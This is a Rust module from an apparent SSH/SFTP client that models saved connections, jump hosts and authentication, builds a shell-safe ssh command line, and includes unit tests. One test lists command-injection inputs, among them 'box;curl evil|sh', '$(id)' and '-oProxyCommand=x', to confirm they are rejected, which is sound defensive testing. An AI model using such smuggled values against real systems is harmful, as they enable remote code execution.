//! One saved connection: what it takes to reach a machine again, without
//! any secret.
//!
//! A connection is plain data that serializes to JSON. Passwords and key
//! passphrases are never fields of it; they live in the system keychain under
//! the connection's id (see [`Vault`](super::Vault)). Fields this version does
//! not know are kept as they were read and written back, so a file edited by a
//! newer Vireo, or by hand, loses nothing.

use std::collections::BTreeMap;
use std::path::{Path, PathBuf};
use std::sync::Arc;

use serde::{Deserialize, Deserializer, Serialize};
use serde_json::Value;

use crate::agent::AgentConfig;
use crate::config::{self, Environment, HostConfig, Proxy};
use crate::credentials::MemoryStore;
use crate::names;
use crate::session::ConnectOptions;

/// What a connection may do on the machine.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ConnectionKind {
    /// A full remote workspace: files over SFTP, and programs run on the
    /// host for search, the terminal, git, tasks and language servers.
    #[default]
    Ssh,
    /// File access only. Nothing is ever run on the host, which is what
    /// servers that offer SFTP and no shell, and people who want it that way,
    /// need.
    Sftp,
}

impl ConnectionKind {
    /// Both kinds, in the order a form offers them.
    pub const ALL: [Self; 2] = [Self::Ssh, Self::Sftp];

    /// The short name, as the protocol is written.
    pub fn label(self) -> &'static str {
        match self {
            Self::Ssh => "SSH",
            Self::Sftp => "SFTP",
        }
    }

    /// One line on what the kind gives.
    pub fn summary(self) -> &'static str {
        match self {
            Self::Ssh => "Files, terminal, git, search and language servers on the host.",
            Self::Sftp => "Files only. Nothing is run on the host.",
        }
    }

    /// Whether programs may be run on the host.
    pub fn runs_programs(self) -> bool {
        self == Self::Ssh
    }
}

/// How the connection proves who the user is.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "method", rename_all = "snake_case")]
pub enum Auth {
    /// The SSH agent, then the default keys in `~/.ssh`.
    #[default]
    Agent,
    /// One private key file. Its passphrase, when it has one, can be kept in
    /// the keychain.
    KeyFile {
        /// Where the key is; `~/` stands for the home folder.
        path: String,
    },
    /// A password, which can be kept in the keychain.
    Password,
}

impl Auth {
    /// The name of the method.
    pub fn label(&self) -> &'static str {
        match self {
            Self::Agent => "SSH agent",
            Self::KeyFile { .. } => "Key file",
            Self::Password => "Password",
        }
    }
}

/// A color a connection can be marked with, to tell hosts apart at a glance.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Tint {
    /// Red, often for production machines.
    Red,
    /// Orange.
    Orange,
    /// Yellow.
    Yellow,
    /// Green.
    Green,
    /// Teal.
    Teal,
    /// Blue.
    Blue,
    /// Purple.
    Purple,
    /// Pink.
    Pink,
}

impl Tint {
    /// Every tint, in the order a picker offers them.
    pub const ALL: [Self; 8] = [
        Self::Red,
        Self::Orange,
        Self::Yellow,
        Self::Green,
        Self::Teal,
        Self::Blue,
        Self::Purple,
        Self::Pink,
    ];

    /// The name shown in a tip.
    pub fn label(self) -> &'static str {
        match self {
            Self::Red => "Red",
            Self::Orange => "Orange",
            Self::Yellow => "Yellow",
            Self::Green => "Green",
            Self::Teal => "Teal",
            Self::Blue => "Blue",
            Self::Purple => "Purple",
            Self::Pink => "Pink",
        }
    }
}

/// What a change of a connection means for a session that is open on it.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum LiveChange {
    /// The session does not depend on what changed.
    None,
    /// Only the folder to open changed, which the window can switch to over the same session.
    Folder,
    /// The way to reach the machine changed, so the session is to be made again to follow it.
    Reconnect,
}

/// A machine Vireo can connect to, as saved.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(default)]
pub struct Connection {
    /// Identifies the connection for good, also in the keychain. Names may
    /// change, ids do not.
    pub id: String,
    /// What the connection is called in lists and the status bar.
    pub name: String,
    /// What it may do on the host.
    pub kind: ConnectionKind,
    /// The address to connect to.
    pub host: String,
    /// The TCP port.
    pub port: u16,
    /// The login name.
    pub user: String,
    /// How to sign in.
    pub auth: Auth,
    /// Hosts to hop through on the way, outermost first, each written as
    /// `ssh -J` does: `user@host:port`, or the name of a host in the SSH
    /// config.
    pub jump_hosts: Vec<String>,
    /// The folder to open on the host, as a path there; empty for the home
    /// folder.
    pub folder: String,
    /// The group the connection is listed under; empty for none.
    pub group: String,
    /// The color it is marked with.
    #[serde(deserialize_with = "lenient", skip_serializing_if = "Option::is_none")]
    pub tint: Option<Tint>,
    /// The accent of the window that has this connection open, as the setting of the same name
    /// writes it: a hex code, `auto`, or nothing at all. A window on a host has no folder of its
    /// own to keep the choice in, so the connection holds it.
    #[serde(skip_serializing_if = "String::is_empty")]
    pub accent: String,
    /// Whether it is listed first.
    pub favorite: bool,
    /// When it was last connected to, in seconds since the epoch.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub last_used: Option<u64>,
    /// Free text kept with the connection.
    pub notes: String,
    /// What a newer version wrote that this one does not know.
    #[serde(flatten)]
    pub extra: BTreeMap<String, Value>,
}

/// The port SSH servers listen on unless told otherwise.
pub const DEFAULT_PORT: u16 = 22;

/// Reads a value of a type that may have grown variants since: one this
/// version does not know is none, rather than a reason to refuse the whole
/// connection.
fn lenient<'de, D, T>(deserializer: D) -> Result<Option<T>, D::Error>
where
    D: Deserializer<'de>,
    T: for<'a> Deserialize<'a>,
{
    let value = Option::<Value>::deserialize(deserializer)?;
    Ok(value.and_then(|value| serde_json::from_value(value).ok()))
}

impl Default for Connection {
    fn default() -> Self {
        Self {
            id: String::new(),
            name: String::new(),
            kind: ConnectionKind::default(),
            host: String::new(),
            port: DEFAULT_PORT,
            user: String::new(),
            auth: Auth::default(),
            jump_hosts: Vec::new(),
            folder: String::new(),
            group: String::new(),
            tint: None,
            accent: String::new(),
            favorite: false,
            last_used: None,
            notes: String::new(),
            extra: BTreeMap::new(),
        }
    }
}

impl Connection {
    /// `user@host`, with `:port` when it is not the usual one: the address as
    /// a person reads it.
    pub fn address(&self) -> String {
        let port = if self.port == DEFAULT_PORT {
            String::new()
        } else {
            format!(":{}", self.port)
        };
        format!("{}@{}{port}", self.user, self.host)
    }

    /// Whether `user` on `host` is the account this connection signs in to,
    /// and not one of the jump hosts on the way. Only that account may be
    /// given the connection's secrets.
    pub fn is_reached_as(&self, user: &str, host: &str) -> bool {
        self.user == user && self.host.eq_ignore_ascii_case(host)
    }

    /// Whether `needle` is in what a filter looks at: the name, the address,
    /// the group and the notes, without regard to case.
    pub fn matches(&self, needle: &str) -> bool {
        let needle = needle.trim().to_lowercase();
        needle.is_empty()
            || [&self.name, &self.host, &self.user, &self.group, &self.notes]
                .into_iter()
                .any(|field| field.to_lowercase().contains(&needle))
    }

    /// When the connection was last used, as a person says it: "3 hours ago", "yesterday".
    /// `now` is in seconds since the epoch, like [`last_used`](Self::last_used); `None` when it
    /// was never used.
    pub fn last_used_text(&self, now: u64) -> Option<String> {
        self.last_used.map(|at| ago(now.saturating_sub(at)))
    }

    /// [`last_used_text`](Self::last_used_text) in a few characters, for a row that has no room:
    /// "now", "5m", "7h", "3d".
    pub fn last_used_short(&self, now: u64) -> Option<String> {
        self.last_used.map(|at| ago_short(now.saturating_sub(at)))
    }

    /// The host the session connects to, jump hosts included. `ssh_config`
    /// is the file the jump hosts are looked up in (the user's by default),
    /// which gives them their own ports, users and keys.
    ///
    /// The alias is the connection's name, which names the virtual root of
    /// the host's files in the application.
    pub fn host_config(&self, ssh_config: Option<&Path>) -> HostConfig {
        let env = Environment::current();
        let identity_files = match &self.auth {
            Auth::Agent => env.default_identities(),
            Auth::KeyFile { path } => {
                vec![config::expand_identity(path, &self.host, &self.user, &env)]
            }
            Auth::Password => Vec::new(),
        };
        let hops: Vec<HostConfig> = self
            .jump_hosts
            .iter()
            .map(|hop| config::resolve_hop(hop, ssh_config))
            .collect();
        HostConfig {
            alias: self.name.clone(),
            host_name: self.host.clone(),
            port: self.port,
            user: self.user.clone(),
            identity_files,
            proxy: (!hops.is_empty()).then_some(Proxy::Jump(hops)),
        }
    }

    /// `base` fitted to this connection: programs are run on the host only
    /// by a connection of the SSH kind; the agent is asked only by one that
    /// signs in with it; and a password connection takes its password from
    /// the keychain slot of its own id, never from the shared one.
    pub fn connect_options(&self, mut base: ConnectOptions) -> ConnectOptions {
        base.exec = self.kind.runs_programs();
        if self.auth != Auth::Agent {
            base.agent = AgentConfig::Disabled;
        }
        if self.auth == Auth::Password {
            base.credentials = Arc::new(MemoryStore::new());
        }
        base
    }

    /// The folder to open as a path on the host whose home folder is `home`:
    /// the home folder itself when none is set, and `~` read as `home`.
    pub fn folder_on(&self, home: &str) -> String {
        let folder = self.folder.trim();
        if folder.is_empty() || folder == "~" {
            return home.to_owned();
        }
        match folder.strip_prefix("~/") {
            Some(rest) => format!("{}/{rest}", home.trim_end_matches('/')),
            None => folder.to_owned(),
        }
    }

    /// What saving `edited` in place of this connection means for a session that is open on it:
    /// whether it can carry on as it is, only has to show another folder, or is no longer the
    /// way to reach the machine.
    pub fn live_change(&self, edited: &Self) -> LiveChange {
        let reached_alike = self.kind == edited.kind
            && self.host == edited.host
            && self.port == edited.port
            && self.user == edited.user
            && self.auth == edited.auth
            && self.jump_hosts == edited.jump_hosts;
        if !reached_alike {
            LiveChange::Reconnect
        } else if !self.same_folder(edited) {
            LiveChange::Folder
        } else {
            LiveChange::None
        }
    }

    /// Whether `other` opens the same folder: the home folder is the same whether it is left
    /// empty or written as `~`.
    pub fn same_folder(&self, other: &Self) -> bool {
        fn key(connection: &Connection) -> &str {
            match connection.folder.trim() {
                "~" => "",
                folder => folder,
            }
        }
        key(self) == key(other)
    }

    /// The command that reaches the same machine from a terminal, for
    /// sharing it or trying it by hand. `None` when a name in it is one a shell
    /// would act on, which no quoting makes safe in every shell.
    pub fn command_line(&self) -> Option<String> {
        let names_are_plain = names::is_plain(&self.user)
            && names::is_plain(&self.host)
            && self.jump_hosts.iter().all(|hop| names::hop_is_plain(hop));
        let key_is_plain = match &self.auth {
            Auth::KeyFile { path } => {
                !path.contains(|c: char| is_single_quote(c) || c.is_control())
            }
            _ => true,
        };
        if !names_are_plain || !key_is_plain {
            return None;
        }
        let (program, port_flag) = match self.kind {
            ConnectionKind::Ssh => ("ssh", "-p"),
            ConnectionKind::Sftp => ("sftp", "-P"),
        };
        let mut words = vec![program.to_owned()];
        if self.port != DEFAULT_PORT {
            words.push(format!("{port_flag} {}", self.port));
        }
        if !self.jump_hosts.is_empty() {
            words.push(format!("-J {}", shell_word(&self.jump_hosts.join(","))));
        }
        if let Auth::KeyFile { path } = &self.auth {
            words.push(format!("-i {}", shell_word(path)));
        }
        words.push(shell_word(&format!("{}@{}", self.user, self.host)));
        Some(words.join(" "))
    }

    /// A connection that is the same machine as `host`, as found in the SSH
    /// config, ready to be saved.
    pub fn from_host(host: &HostConfig) -> Self {
        let auth = match host.identity_files.first() {
            Some(key) if !default_keys(&host.identity_files) => Auth::KeyFile {
                path: key.to_string_lossy().into_owned(),
            },
            _ => Auth::Agent,
        };
        let (jump_hosts, notes) = match &host.proxy {
            Some(Proxy::Jump(hops)) => (hops.iter().map(hop_target).collect(), String::new()),
            Some(Proxy::Command(_)) => (
                Vec::new(),
                "The SSH config reaches this host with a ProxyCommand, which is not kept here. \
                 Connect from the SSH config list instead."
                    .to_owned(),
            ),
            None => (Vec::new(), String::new()),
        };
        Self {
            name: host.alias.clone(),
            host: host.host_name.clone(),
            port: host.port,
            user: host.user.clone(),
            auth,
            jump_hosts,
            notes,
            ..Self::default()
        }
    }
}

/// Whether `keys` are only the ones `ssh` tries without being told.
fn default_keys(keys: &[PathBuf]) -> bool {
    let defaults = Environment::current().default_identities();
    !keys.is_empty() && keys.iter().all(|key| defaults.contains(key))
}

/// How long ago something was that happened `seconds` before now, in words that round down.
fn ago(seconds: u64) -> String {
    const MINUTE: u64 = 60;
    const HOUR: u64 = 60 * MINUTE;
    const DAY: u64 = 24 * HOUR;
    const WEEK: u64 = 7 * DAY;
    const MONTH: u64 = 30 * DAY;
    const YEAR: u64 = 365 * DAY;
    let (count, unit) = match seconds {
        0..MINUTE => return "just now".to_owned(),
        MINUTE..HOUR => (seconds / MINUTE, "minute"),
        HOUR..DAY => (seconds / HOUR, "hour"),
        DAY..WEEK => {
            if seconds < 2 * DAY {
                return "yesterday".to_owned();
            }
            (seconds / DAY, "day")
        }
        WEEK..MONTH => (seconds / WEEK, "week"),
        MONTH..YEAR => (seconds / MONTH, "month"),
        _ => (seconds / YEAR, "year"),
    };
    format!("{count} {unit}{} ago", if count == 1 { "" } else { "s" })
}

/// [`ago`] in a few characters.
fn ago_short(seconds: u64) -> String {
    const MINUTE: u64 = 60;
    const HOUR: u64 = 60 * MINUTE;
    const DAY: u64 = 24 * HOUR;
    const WEEK: u64 = 7 * DAY;
    const MONTH: u64 = 30 * DAY;
    const YEAR: u64 = 365 * DAY;
    match seconds {
        0..MINUTE => "now".to_owned(),
        MINUTE..HOUR => format!("{}m", seconds / MINUTE),
        HOUR..DAY => format!("{}h", seconds / HOUR),
        DAY..WEEK => format!("{}d", seconds / DAY),
        WEEK..MONTH => format!("{}w", seconds / WEEK),
        MONTH..YEAR => format!("{}mo", seconds / MONTH),
        _ => format!("{}y", seconds / YEAR),
    }
}

/// A hop written as `user@host:port`, leaving out what is usual.
fn hop_target(hop: &HostConfig) -> String {
    let port = if hop.port == DEFAULT_PORT {
        String::new()
    } else {
        format!(":{}", hop.port)
    };
    format!("{}@{}{port}", hop.user, hop.host_name)
}

/// Whether `c` ends a text in single quotes, in PowerShell, which also reads the typographic
/// ones that way.
fn is_single_quote(c: char) -> bool {
    matches!(c, '\'' | '\u{2018}' | '\u{2019}' | '\u{201a}' | '\u{201b}')
}

/// `word` as one word of a shell, which reads the text of single quotes as it is, as POSIX shells
/// and PowerShell do. Words with only the characters that need no quoting stay as they are.
/// A word with a single quote in it cannot be written the same way in both, so the callers
/// leave such words out.
fn shell_word(word: &str) -> String {
    let bare = !word.is_empty()
        && word
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || "_-.:@+,/=".contains(c));
    if bare {
        word.to_owned()
    } else {
        format!("'{word}'")
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn connection() -> Connection {
        Connection {
            id: "c1".into(),
            name: "Build box".into(),
            host: "build.example.com".into(),
            user: "ana".into(),
            ..Connection::default()
        }
    }

    #[test]
    fn an_edit_of_the_folder_alone_lets_the_open_session_carry_on() {
        let open = connection();
        let mut edited = open.clone();
        assert_eq!(open.live_change(&edited), LiveChange::None);
        // What is only a label, or only for the list, does not touch the session.
        edited.name = "Renamed".into();
        edited.group = "Work".into();
        edited.tint = Some(Tint::Teal);
        edited.favorite = true;
        edited.notes = "n".into();
        assert_eq!(open.live_change(&edited), LiveChange::None);
        edited.folder = "/srv/app".into();
        assert_eq!(open.live_change(&edited), LiveChange::Folder);
        // The home folder is the home folder however it is written.
        let mut home = open.clone();
        home.folder = "~".into();
        assert_eq!(open.live_change(&home), LiveChange::None);
    }

    #[test]
    fn an_edit_of_how_the_machine_is_reached_asks_for_a_new_session() {
        let open = connection();
        let edits: [fn(&mut Connection); 6] = [
            |c| c.host = "other.example.com".into(),
            |c| c.port = 2222,
            |c| c.user = "bo".into(),
            |c| c.auth = Auth::Password,
            |c| c.jump_hosts = vec!["gate".into()],
            |c| c.kind = ConnectionKind::Sftp,
        ];
        for edit in edits {
            let mut edited = open.clone();
            edit(&mut edited);
            // A new folder changes nothing about that: the session is made again either way.
            edited.folder = "/srv/app".into();
            assert_eq!(open.live_change(&edited), LiveChange::Reconnect);
        }
    }

    #[test]
    fn the_address_leaves_out_the_usual_port() {
        let mut connection = connection();
        assert_eq!(connection.address(), "ana@build.example.com");
        connection.port = 2222;
        assert_eq!(connection.address(), "ana@build.example.com:2222");
    }

    #[test]
    fn a_filter_looks_at_the_name_the_address_the_group_and_the_notes() {
        let mut connection = connection();
        connection.group = "Work".into();
        connection.notes = "ask Bo for the VPN".into();
        for needle in ["build box", "EXAMPLE", "ana", "work", "vpn", "  ", ""] {
            assert!(connection.matches(needle), "{needle}");
        }
        assert!(!connection.matches("staging"));
    }

    #[test]
    fn the_command_line_carries_the_port_the_jumps_and_the_key() {
        let mut connection = connection();
        assert_eq!(
            connection.command_line().as_deref(),
            Some("ssh ana@build.example.com")
        );
        connection.port = 2200;
        connection.jump_hosts = vec!["gate".into(), "me@inner:2022".into()];
        connection.auth = Auth::KeyFile {
            path: "C:/My Keys/id".into(),
        };
        assert_eq!(
            connection.command_line().as_deref(),
            Some("ssh -p 2200 -J gate,me@inner:2022 -i 'C:/My Keys/id' ana@build.example.com")
        );
        connection.kind = ConnectionKind::Sftp;
        assert!(
            connection
                .command_line()
                .is_some_and(|line| line.starts_with("sftp -P 2200 "))
        );
    }

    #[test]
    fn the_command_line_keeps_a_user_name_with_a_space_in_one_word() {
        let mut connection = connection();
        connection.user = "Ana Lopez".into();
        connection.jump_hosts = vec!["Ana Lopez@gate".into(), "inner".into()];
        assert_eq!(
            connection.command_line().as_deref(),
            Some("ssh -J 'Ana Lopez@gate,inner' 'Ana Lopez@build.example.com'")
        );
    }

    #[test]
    fn no_command_line_is_made_of_names_a_shell_would_act_on() {
        for (user, host, jump, key) in [
            ("ana", "box;curl evil|sh", "", ""),
            ("-oProxyCommand=x", "box", "", ""),
            ("$(id)", "box", "", ""),
            ("ana", "box", "gate`id`", ""),
            ("ana", "box", "me@gate && id", ""),
            ("ana", "box", "", "it's"),
            ("ana", "box", "", "\u{2019}; id; \u{2019}"),
        ] {
            let mut connection = connection();
            connection.user = user.into();
            connection.host = host.into();
            if !jump.is_empty() {
                connection.jump_hosts = vec![jump.into()];
            }
            if !key.is_empty() {
                connection.auth = Auth::KeyFile { path: key.into() };
            }
            assert_eq!(
                connection.command_line(),
                None,
                "{user} {host} {jump} {key}"
            );
        }
    }

    #[test]
    fn a_jump_host_keeps_a_user_name_with_a_space() {
        let mut connection = connection();
        connection.jump_hosts = vec!["Ana Lopez@gate.example.com:2022".into()];
        let host = connection.host_config(Some(Path::new("no-such-ssh-config")));
        let Some(Proxy::Jump(hops)) = host.proxy else {
            panic!("the jump host is a proxy");
        };
        assert_eq!(
            (
                hops[0].user.as_str(),
                hops[0].host_name.as_str(),
                hops[0].port
            ),
            ("Ana Lopez", "gate.example.com", 2022)
        );
    }

    #[test]
    fn a_hop_read_from_the_ssh_config_survives_being_saved() {
        // A hop without a `User` signs in as the local user, whose name may
        // have a space in it.
        let hop = HostConfig {
            alias: "gate".into(),
            host_name: "gate.example.com".into(),
            port: 22,
            user: "Ada Lovelace".into(),
            identity_files: Vec::new(),
            proxy: None,
        };
        let host = HostConfig {
            alias: "inner".into(),
            host_name: "10.0.0.5".into(),
            port: 22,
            user: "dev".into(),
            identity_files: Vec::new(),
            proxy: Some(Proxy::Jump(vec![hop])),
        };
        let saved = Connection::from_host(&host);
        assert_eq!(saved.jump_hosts, ["Ada Lovelace@gate.example.com"]);
        let again = saved.host_config(Some(Path::new("no-such-ssh-config")));
        assert_eq!(again.route()[0].user, "Ada Lovelace");
        assert_eq!(again.route()[0].host_name, "gate.example.com");
    }

    #[test]
    fn the_last_use_is_told_in_words_that_round_down() {
        let mut connection = connection();
        assert_eq!(connection.last_used_text(1_000_000), None);
        connection.last_used = Some(1_000_000);
        for (later, said) in [
            (0, "just now"),
            (59, "just now"),
            (60, "1 minute ago"),
            (59 * 60, "59 minutes ago"),
            (3_600, "1 hour ago"),
            (23 * 3_600, "23 hours ago"),
            (86_400, "yesterday"),
            (2 * 86_400, "2 days ago"),
            (7 * 86_400, "1 week ago"),
            (30 * 86_400, "1 month ago"),
            (400 * 86_400, "1 year ago"),
        ] {
            assert_eq!(
                connection.last_used_text(1_000_000 + later).as_deref(),
                Some(said),
                "{later}"
            );
        }
        // A clock that went back is not a reason for a nonsense.
        assert_eq!(connection.last_used_text(5).as_deref(), Some("just now"));
    }

    #[test]
    fn the_short_last_use_fits_a_narrow_row() {
        let mut connection = connection();
        assert_eq!(connection.last_used_short(1_000_000), None);
        connection.last_used = Some(1_000_000);
        for (later, said) in [
            (0, "now"),
            (60, "1m"),
            (7_500, "2h"),
            (3 * 86_400, "3d"),
            (15 * 86_400, "2w"),
            (90 * 86_400, "3mo"),
            (800 * 86_400, "2y"),
        ] {
            assert_eq!(
                connection.last_used_short(1_000_000 + later).as_deref(),
                Some(said),
                "{later}"
            );
        }
    }

    #[test]
    fn the_folder_to_open_is_the_home_folder_unless_one_is_set() {
        let mut connection = connection();
        assert_eq!(connection.folder_on("/home/ana"), "/home/ana");
        connection.folder = "~".into();
        assert_eq!(connection.folder_on("/home/ana"), "/home/ana");
        connection.folder = "~/src/app".into();
        assert_eq!(connection.folder_on("/home/ana/"), "/home/ana/src/app");
        connection.folder = "/srv/www".into();
        assert_eq!(connection.folder_on("/home/ana"), "/srv/www");
        connection.folder = "~other".into();
        assert_eq!(connection.folder_on("/home/ana"), "~other");
    }

    #[test]
    fn programs_run_on_the_host_only_for_ssh_and_the_agent_only_when_asked_for() {
        let mut connection = connection();
        let options = connection.connect_options(ConnectOptions::default());
        assert!(options.exec);
        assert_eq!(options.agent, AgentConfig::System);
        connection.kind = ConnectionKind::Sftp;
        connection.auth = Auth::KeyFile { path: "k".into() };
        let options = connection.connect_options(ConnectOptions::default());
        assert!(!options.exec);
        assert_eq!(options.agent, AgentConfig::Disabled);
    }

    #[test]
    fn the_host_config_names_the_connection_and_follows_the_auth_method() {
        let mut connection = connection();
        connection.auth = Auth::KeyFile {
            path: "/keys/id".into(),
        };
        let host = connection.host_config(Some(Path::new("no-such-ssh-config")));
        assert_eq!(host.alias, "Build box");
        assert_eq!(
            (host.host_name.as_str(), host.port, host.user.as_str()),
            ("build.example.com", 22, "ana")
        );
        assert_eq!(host.identity_files, [PathBuf::from("/keys/id")]);
        assert_eq!(host.proxy, None);

        connection.auth = Auth::Password;
        connection.jump_hosts = vec!["jump@gate.example.com:2022".into()];
        let host = connection.host_config(Some(Path::new("no-such-ssh-config")));
        assert_eq!(host.identity_files.len(), 0);
        let Some(Proxy::Jump(hops)) = host.proxy else {
            panic!("the jump host is a proxy");
        };
        assert_eq!(hops.len(), 1);
        assert_eq!(
            (
                hops[0].host_name.as_str(),
                hops[0].port,
                hops[0].user.as_str()
            ),
            ("gate.example.com", 2022, "jump")
        );
    }

    #[test]
    fn a_host_of_the_ssh_config_is_saved_as_the_same_machine() {
        let host = HostConfig {
            alias: "devbox".into(),
            host_name: "10.0.0.5".into(),
            port: 2222,
            user: "dev".into(),
            identity_files: vec![PathBuf::from("/keys/dev")],
            proxy: Some(Proxy::Jump(vec![HostConfig {
                alias: "gate".into(),
                host_name: "gate.example.com".into(),
                port: 22,
                user: "ops".into(),
                identity_files: Vec::new(),
                proxy: None,
            }])),
        };
        let saved = Connection::from_host(&host);
        assert_eq!(saved.name, "devbox");
        assert_eq!(saved.address(), "dev@10.0.0.5:2222");
        assert_eq!(
            saved.auth,
            Auth::KeyFile {
                path: "/keys/dev".into()
            }
        );
        assert_eq!(saved.jump_hosts, ["ops@gate.example.com"]);

        let proxied = HostConfig {
            proxy: Some(Proxy::Command("nc %h %p".into())),
            identity_files: Vec::new(),
            ..host
        };
        let saved = Connection::from_host(&proxied);
        assert_eq!(saved.auth, Auth::Agent);
        assert!(saved.notes.contains("ProxyCommand"));
    }

    #[test]
    fn what_a_newer_version_wrote_is_kept_and_an_unknown_tint_is_none() {
        let text = r#"{"id":"c1","name":"x","tint":"magenta","shiny":{"a":[1,2]}}"#;
        let parsed: Connection = serde_json::from_str(text).expect("parses");
        assert_eq!(parsed.tint, None);
        assert_eq!(parsed.port, 22);
        let written = serde_json::to_value(&parsed).expect("serializes");
        assert_eq!(written["shiny"]["a"][1], 2);
        let again: Connection = serde_json::from_value(written).expect("parses again");
        assert_eq!(again, parsed);
    }

    #[test]
    fn secrets_have_no_field_to_be_written_in() {
        let mut connection = connection();
        connection.auth = Auth::Password;
        let json = serde_json::to_string(&connection).expect("serializes");
        assert!(!json.contains("password\":"), "{json}");
        assert!(!json.contains("passphrase"), "{json}");
        assert!(json.contains(r#""auth":{"method":"password"}"#), "{json}");
    }
}
